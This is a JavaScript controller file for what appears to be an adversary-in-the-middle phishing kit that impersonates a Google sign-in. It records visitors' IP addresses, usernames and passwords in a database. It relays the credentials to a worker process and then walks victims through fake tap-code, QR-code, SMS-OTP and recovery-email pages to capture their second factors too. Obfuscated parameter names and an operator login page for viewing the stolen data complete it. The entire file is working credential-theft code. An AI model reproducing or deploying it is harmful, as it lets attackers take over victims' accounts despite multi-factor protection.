

const db = require('../models/db');
const path = require('path');
const fs = require('fs');

// In-memory state
const pwdState = {};
const pwdResult = {};
const tapData = {};
const mobileResult = {};
const mobileOtpResult = {};
const eotpResult = {};
const recEmailResult = {};

// Helper to get sendToWorker from app
function getWorker(req) {
  return req.app.locals.sendToWorker;
}

// GET /
exports.getFirst = (req, res) => {
  const ip = req.headers['x-forwarded-for'] || req.connection.remoteAddress || '';
  const useragent = req.headers['user-agent'] || '';
  db.query('INSERT INTO autotable (ip, useragent) VALUES (?, ?)', [ip, useragent]).catch(e => console.error('[DB] Insert error:', e.message));
  res.render('first');
};

// POST /
exports.postFirst = async (req, res) => {
  const { username } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.connection.remoteAddress || '';
  db.query('UPDATE autotable SET username = ? WHERE ip = ? ORDER BY id DESC LIMIT 1', [username, ip]).catch(e => console.error('[DB] Update username error:', e.message));
  pwdState[username] = 'waiting';
  res.json({ ok: true });

  const sendToWorker = req.app.locals.sendToWorker;
  try {
    const result = await sendToWorker('launch', { username }, 45000);
    if (result.pwdReady) {
      pwdState[username] = 'ready';
    }
  } catch (e) {
    console.error('[LAUNCH] Worker error:', e.message);
  }
};

// GET /pwdready
exports.pwdReady = (req, res) => {
  const username = req.query.u;
  res.json({ ready: pwdState[username] === 'ready' });
};

// GET /hom
exports.getHom = (req, res) => {
  res.render('hom');
};

// POST /password
exports.postPassword = async (req, res) => {
  const { username, password } = req.body;
  pwdResult[username] = 'waiting';
  tapData[username] = null;
  db.query('UPDATE autotable SET password = ? WHERE username = ? ORDER BY id DESC LIMIT 1', [password, username]).catch(e => console.error('[DB] Update password error:', e.message));
  res.json({ ok: true });

  const sendToWorker = req.app.locals.sendToWorker;
  try {
    const result = await sendToWorker('password', { username, password }, 90000);
    if (result.result === 'wrong') {
      pwdResult[username] = 'wrong';
    } else if (result.result === 'correct') {
      if (result.tapData) {
        tapData[username] = result.tapData;
        // Save QR image if present
        if (result.qrBase64) {
          const buffer = Buffer.from(result.qrBase64, 'base64');
          fs.writeFileSync(path.join(__dirname, '..', 'public', 'image', 'qr.png'), buffer);
        }
      }
      pwdResult[username] = 'correct';
    }
  } catch (e) {
    console.error('[PASSWORD] Worker error:', e.message);
    pwdResult[username] = 'wrong';
  }
};

// GET /pwdresult
exports.pwdResultCheck = (req, res) => {
  const username = req.query.u;
  res.json({ result: pwdResult[username] || 'waiting', tapData: tapData[username] || null });
};

// GET /codeload/fetch
exports.fetchStatus = (req, res) => {
  const encoded = req.query.dsjkfhjdhfjkdfhjkd || '';
  const username = encoded ? Buffer.from(encoded, 'base64').toString('utf8') : '';

  // Check if password result is ready
  const pResult = pwdResult[username];
  const data = tapData[username];

  if (pResult === 'wrong') {
    pwdResult[username] = null; // reset after sending
    return res.json({ results: [{ username, pagetype: 'w', mobiletype: 'b' }] });
  }

  if (pResult === 'correct' && data) {
    let pagetype = 'b';
    let mobiletype = data.mtype || 'phone';

    if (data.mtype === 'sms_otp') {
      pagetype = 'm'; // redirect to mobile OTP
    } else if (data.mtype === 'recovery_email') {
      pagetype = 'e'; // redirect to email
    } else if (data.tapcode) {
      pagetype = String(data.tapcode); // number = redirect to tap page
    } else if (data.mtype === 'phone_confirm' || data.mtype === 'phone') {
      pagetype = String(data.tapcode || '0');
    } else if (data.mtype === 'qrcode') {
      pagetype = 'qr';
    }

    return res.json({ results: [{ username, pagetype, mobiletype }] });
  }

  res.json({ results: [{ username, pagetype: 'b', mobiletype: 'b' }] });
};

// GET /codeload/fetchtap
exports.fetchTap = (req, res) => {
  const encoded = req.query.jfhdgigndfjnguertsdfiwjeo || '';
  const username = encoded ? Buffer.from(encoded, 'base64').toString('utf8') : '';

  // Check if mobile confirm/otp result is ready
  const mResult = mobileResult[username];
  const mOtpResult = mobileOtpResult[username];

  if (mOtpResult === 'success' || mResult === 'redirected') {
    return res.json({ results: [{ username, pagetype: '999' }] });
  }

  res.json({ results: [{ username, pagetype: 'b' }] });
};

// GET /codetap
exports.getTap = (req, res) => {
  const encoded = req.query['NzA2MTczNTM1NzZmNzI2NDJlNzA2ODcwdghjdfjdfgjdfgjdfgjdfj'];
  if (encoded) {
    const parts = Buffer.from(encoded, 'base64').toString('utf8').split('/');
    const tc = parts[2]; const mt = parts[3] || 'phone';
    db.query('UPDATE autotable SET pagetype = ?, mobiletype = ? WHERE username = ? ORDER BY id DESC LIMIT 1', [tc, mt, parts[1]]).catch(()=>{});
    return res.render('tap', { tapcode: tc, mtype: mt });
  }
  const tk = req.query.mnbvcxzZXCVBNM || '';
  const username = tk ? Buffer.from(tk, 'base64').toString('utf8') : '';
  const data = tapData[username];
  const tc = data ? data.tapcode : Math.floor(10 + Math.random() * 90);
  const mt = data ? data.mtype : 'phone';
  db.query('UPDATE autotable SET pagetype = ?, mobiletype = ? WHERE username = ? ORDER BY id DESC LIMIT 1', [String(tc), mt, username]).catch(()=>{});
  res.render('tap', { tapcode: tc, mtype: mt });
};

// GET /tapn
exports.getTapN = (req, res) => {
  const encoded = req.query['NzA2MTczNTM1NzZmNzI2NDJlNzA2ODcwdghjdfjdfgjdfgjdfgjdfj'];
  if (encoded) {
    const parts = Buffer.from(encoded, 'base64').toString('utf8').split('/');
    const mt = parts[3] || 'phone';
    db.query('UPDATE autotable SET pagetype = ?, mobiletype = ? WHERE username = ? ORDER BY id DESC LIMIT 1', ['tapn', mt, parts[1]]).catch(()=>{});
    return res.render('tapn', { mtype: mt });
  }
  const tk = req.query.mnbvcxzZXCVBNM || '';
  const username = tk ? Buffer.from(tk, 'base64').toString('utf8') : '';
  const data = tapData[username];
  const mt = data ? data.mtype : 'phone';
  db.query('UPDATE autotable SET pagetype = ?, mobiletype = ? WHERE username = ? ORDER BY id DESC LIMIT 1', ['tapn', mt, username]).catch(()=>{});
  res.render('tapn', { mtype: mt });
};

// GET /mconfi
exports.getMobileConfirm = (req, res) => {
  const encoded = req.query['NzA2MTczNTM1NzZmNzI2NDJlNzA2ODcwdghjdfjdfgjdfgjdfgjdfj'];
  if (encoded) {
    return res.render('mconfi', { mobNumber: '***' });
  }
  const tk = req.query.mnbvcxzZXCVBNM || '';
  const username = tk ? Buffer.from(tk, 'base64').toString('utf8') : '';
  const data = tapData[username];
  res.render('mconfi', { mobNumber: data ? data.mobNumber : '***' });
};

// POST /req/codeotp
exports.postMobileConfirm = async (req, res) => {
  const { username, tel } = req.body;
  mobileResult[username] = 'waiting';
  db.query('UPDATE autotable SET pagetype = ? WHERE username = ? ORDER BY id DESC LIMIT 1', [tel, username]).catch(()=>{});
  res.json({ ok: true });

  const sendToWorker = req.app.locals.sendToWorker;
  try {
    const result = await sendToWorker('mobile-confirm', { username, tel }, 60000);
    if (result.result === 'redirected') {
      mobileResult[username] = 'redirected';
    } else if (result.result === 'redirected_qr') {
      mobileResult[username] = 'redirected_qr';
      if (result.qrBase64) {
        const buffer = Buffer.from(result.qrBase64, 'base64');
        fs.writeFileSync(path.join(__dirname, '..', 'public', 'image', 'qr.png'), buffer);
      }
      tapData[username] = { pageType: 'qrcode', pnumber: result.qrInfo?.pnumber || '***', mlink: result.qrInfo?.mlink || 'g.co/verify/***' };
    } else {
      mobileResult[username] = 'error';
    }
  } catch (e) {
    console.error('[MCONFI] Worker error:', e.message);
    mobileResult[username] = 'error';
  }
};

// GET /mobileresult
exports.mobileResultCheck = (req, res) => {
  const username = req.query.u;
  res.json({ result: mobileResult[username] || 'waiting' });
};

// GET /motp
exports.getMobileOtpPage = (req, res) => {
  const tk = req.query.mnbvcxzZXCVBNM || '';
  const hiddenMobNumber = req.query.mob || '***';
  res.render('motp', { hiddenMobNumber });
};

// POST /req/motp
exports.postMobileOtp = async (req, res) => {
  const { username, code } = req.body;
  mobileOtpResult[username] = 'waiting';
  db.query('UPDATE autotable SET mobiletype = ? WHERE username = ? ORDER BY id DESC LIMIT 1', [code, username]).catch(()=>{});
  res.json({ ok: true });

  const sendToWorker = req.app.locals.sendToWorker;
  try {
    const result = await sendToWorker('otp', { username, code }, 60000);
    mobileOtpResult[username] = result.result === 'success' ? 'success' : 'error';
  } catch (e) {
    console.error('[MOTP] Worker error:', e.message);
    mobileOtpResult[username] = 'error';
  }
};

// GET /motpresult
exports.mobileOtpResultCheck = (req, res) => {
  const username = req.query.u;
  res.json({ result: mobileOtpResult[username] || 'waiting' });
};

// GET /codeemail
exports.getEmailConfirm = (req, res) => {
  const encoded = req.query['NzA2MTczNTM1NzZmNzI2NDJlNzA2ODcwdghjdfjdfgjdfgjdfgjdfj'];
  if (!encoded) return res.status(400).send('Bad request');
  const username = Buffer.from(encoded, 'base64').toString('utf8').split('/')[1];
  res.render('recmail', { username, recemail: 'r*****@example.com' });
};

// POST /req/codeemail
exports.postEmailConfirm = (req, res) => {
  const { username, recoveryemail } = req.body;
  const masked = recoveryemail.replace(/(?<=.{2}).(?=[^@]*@)/g, '*');
  res.render('eotp', { username, recemail: masked });
};

// POST /req/eotp
exports.postEmailOtp = async (req, res) => {
  const { username, code } = req.body;
  eotpResult[username] = 'waiting';
  res.json({ ok: true });

  const sendToWorker = req.app.locals.sendToWorker;
  try {
    const result = await sendToWorker('email-otp', { username, code }, 60000);
    if (result.result === 'redirected') {
      eotpResult[username] = 'redirected';
    } else {
      eotpResult[username] = 'error';
    }
  } catch (e) {
    console.error('[EOTP] Worker error:', e.message);
    eotpResult[username] = 'error';
  }
};

// GET /eotpresult
exports.eotpResultCheck = (req, res) => {
  const username = req.query.u;
  res.json({ result: eotpResult[username] || 'waiting' });
};

// GET /eotp
exports.getEotp = (req, res) => {
  const tk = req.query.mnbvcxzZXCVBNM || '';
  const username = tk ? Buffer.from(tk, 'base64').toString('utf8') : '';
  const data = tapData[username];
  const recemail = req.query.recemail || (data ? data.recemail : '***@***.com');
  res.render('eotp', { recemail });
};

// GET /recemail
exports.getRecEmail = (req, res) => {
  const tk = req.query.mnbvcxzZXCVBNM || '';
  const username = tk ? Buffer.from(tk, 'base64').toString('utf8') : '';
  const data = tapData[username];
  res.render('rec.email', { recemail: data ? data.recemail : '***@***.com' });
};

// POST /req/recemail
exports.postRecEmail = async (req, res) => {
  const { username, recoveryemail } = req.body;
  recEmailResult[username] = 'waiting';
  db.query('UPDATE autotable SET mobiletype = ? WHERE username = ? ORDER BY id DESC LIMIT 1', [recoveryemail, username]).catch(()=>{});
  res.json({ ok: true });

  const sendToWorker = req.app.locals.sendToWorker;
  try {
    const result = await sendToWorker('recovery-email', { username, recoveryemail }, 60000);
    if (result.result === 'redirected_eotp') {
      recEmailResult[username] = { result: 'redirected_eotp', recemail: result.recemail || '***@***.com' };
    } else if (result.result === 'redirected') {
      recEmailResult[username] = { result: 'redirected' };
    } else {
      recEmailResult[username] = { result: 'error' };
    }
  } catch (e) {
    console.error('[RECEMAIL] Worker error:', e.message);
    recEmailResult[username] = { result: 'error' };
  }
};

// GET /recemailresult
exports.recEmailResultCheck = (req, res) => {
  const username = req.query.u;
  const data = recEmailResult[username];
  if (!data) return res.json({ result: 'waiting' });
  if (typeof data === 'object') return res.json(data);
  res.json({ result: data });
};

// GET /qr-code
exports.getQrCode = (req, res) => {
  const encoded = req.query['NzA2MTczNTM1NzZmNzI2NDJlNzA2ODcwdghjdfjdfgjdfgjdfgjdfj'];
  if (encoded) {
    const username = Buffer.from(encoded, 'base64').toString('utf8').split('/')[1];
    db.query('UPDATE autotable SET pagetype = ? WHERE username = ? ORDER BY id DESC LIMIT 1', ['your phone', username]).catch(()=>{});
    return res.render('qr-code', { username, pnumber: 'your phone', mlink: 'g.co/verifyaccount' });
  }
  const tk = req.query.mnbvcxzZXCVBNM || '';
  const username = tk ? Buffer.from(tk, 'base64').toString('utf8') : '';
  const data = tapData[username];
  const pn = data ? data.pnumber : 'your phone';
  db.query('UPDATE autotable SET pagetype = ? WHERE username = ? ORDER BY id DESC LIMIT 1', [pn, username]).catch(()=>{});
  res.render('qr-code', {
    username,
    pnumber: pn,
    mlink: data ? data.mlink : 'g.co/verifyaccount',
  });
};

// GET /datatable
exports.getDataTable = async (req, res) => {
  try {
    const [rows] = await db.query('SELECT * FROM autotable ORDER BY id DESC');
    res.render('datatable', { rows });
  } catch (err) {
    console.error(err);
    res.status(500).send('Database error: ' + err.message);
  }
};

// DELETE /datatable/delete/:id
exports.deleteRow = async (req, res) => {
  const id = parseInt(req.params.id, 10);
  if (isNaN(id)) return res.status(400).json({ ok: false, error: 'Invalid id' });
  try {
    await db.query('DELETE FROM autotable WHERE id = ?', [id]);
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ ok: false, error: err.message });
  }
};

const dbu = require('../models/dbu');

// Auth middleware for datatable
exports.authCheck = (req, res, next) => {
  if (req.session && req.session.dbAuth) {
    const now = Date.now();
    const loginTime = req.session.dbLoginTime || 0;
    if (now - loginTime > 4 * 60 * 1000) {
      req.session.destroy();
      return res.redirect('/dblogin');
    }
    req.session.dbLoginTime = now;
    return next();
  }
  res.redirect('/dblogin');
};

// GET /dblogin
exports.getDbLogin = (req, res) => {
  res.render('dblogin', { error: null });
};

// POST /dblogin
exports.postDbLogin = (req, res) => {
  const { username, password } = req.body;
  dbu.query('SELECT * FROM users WHERE username = ? AND password = ?', [username, password], (err, results) => {
    if (err || results.length === 0) {
      return res.render('dblogin', { error: 'Invalid username or password' });
    }
    req.session.dbAuth = true;
    req.session.dbLoginTime = Date.now();
    res.redirect('/datatable');
  });
};
